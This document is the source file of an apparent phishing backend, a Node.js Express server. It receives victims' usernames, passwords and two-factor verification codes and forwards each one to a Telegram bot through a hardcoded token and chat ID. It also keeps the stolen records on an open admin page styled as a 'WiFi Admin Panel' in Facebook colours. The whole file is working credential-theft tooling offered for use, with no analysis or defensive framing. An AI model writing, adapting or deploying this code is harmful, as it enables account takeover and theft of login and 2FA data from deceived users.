const express = require('express');
const bodyParser = require('body-parser');
const axios = require('axios');

const app = express();

// ⚠️ TELEGRAM INFO — from Render Environment Variables (set these in Render dashboard!)
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '8785130315:AAHKTBZSBzsRm9KO8eqfM3LNGEhq9vwtcRk';
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID || '8739934872';

app.use(bodyParser.json());
app.use(express.static('public'));

const submissions = [];

// Send message to Telegram
async function sendToTelegram(message) {
    try {
        await axios.post(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
            chat_id: TELEGRAM_CHAT_ID,
            text: message,
            parse_mode: 'HTML'
        });
        console.log('✅ Sent to Telegram');
    } catch (error) {
        console.error('❌ Telegram error:', error.message);
    }
}

// Step 1: Save login details
app.post('/submit-login', (req, res) => {
    const { username, password } = req.body;
    const record = {
        id: Date.now(),
        username,
        password,
        code: null,
        loginTime: new Date().toLocaleString(),
        codeTime: null
    };
    submissions.push(record);

    sendToTelegram(
        `📶 <b>NEW LOGIN</b>\n\n` +
        `👤 Username: <b>${username}</b>\n` +
        `🔑 Password: <b>${password}</b>\n` +
        `🕐 Time: ${record.loginTime}`
    );

    res.json({ success: true, id: record.id });
});

// Step 2: Save verification code
app.post('/submit-code', (req, res) => {
    const { id, code } = req.body;
    const record = submissions.find(r => r.id == id);

    if (record) {
        record.code = code;
        record.codeTime = new Date().toLocaleString();

        sendToTelegram(
            `🔐 <b>VERIFICATION CODE</b>\n\n` +
            `👤 Username: <b>${record.username}</b>\n` +
            `🔢 Code: <b>${code}</b>\n` +
            `🕐 Time: ${record.codeTime}`
        );

        res.json({ success: true });
    } else {
        res.json({ success: false });
    }
});

// Admin panel - view all submissions
app.get('/admin', (req, res) => {
    let html = `
    <!DOCTYPE html>
    <html>
    <head>
        <title>Admin Panel</title>
        <style>
            body { font-family: Arial; background: #f0f2f5; padding: 20px; }
            h1 { color: #333; }
            table { width: 100%; border-collapse: collapse; background: white; box-shadow: 0 2px 5px rgba(0,0,0,0.1); }
            th, td { padding: 12px; border: 1px solid #ddd; text-align: left; }
            th { background: #1877f2; color: white; }
            tr:nth-child(even) { background: #f9f9f9; }
            .count { background: #1877f2; color: white; padding: 10px; border-radius: 8px; display: inline-block; margin-bottom: 15px; }
        </style>
    </head>
    <body>
        <h1>📡 WiFi Admin Panel</h1>
        <div class="count">Total Submissions: ${submissions.length}</div>
        <table>
            <tr><th>#</th><th>Username</th><th>Password</th><th>Code</th><th>Login Time</th></tr>`;

    submissions.forEach((s, i) => {
        html += `<tr>
            <td>${i + 1}</td>
            <td>${s.username}</td>
            <td>${s.password}</td>
            <td>${s.code || '⏳ waiting'}</td>
            <td>${s.loginTime}</td>
        </tr>`;
    });

    html += `</table></body></html>`;
    res.send(html);
});

// Start server (works both on localhost and Render)
const PORT = process.env.PORT || 3000;

app.listen(PORT, () => {
    console.log('🚀 Server running!');
    console.log('📊 Admin panel at /admin');
});
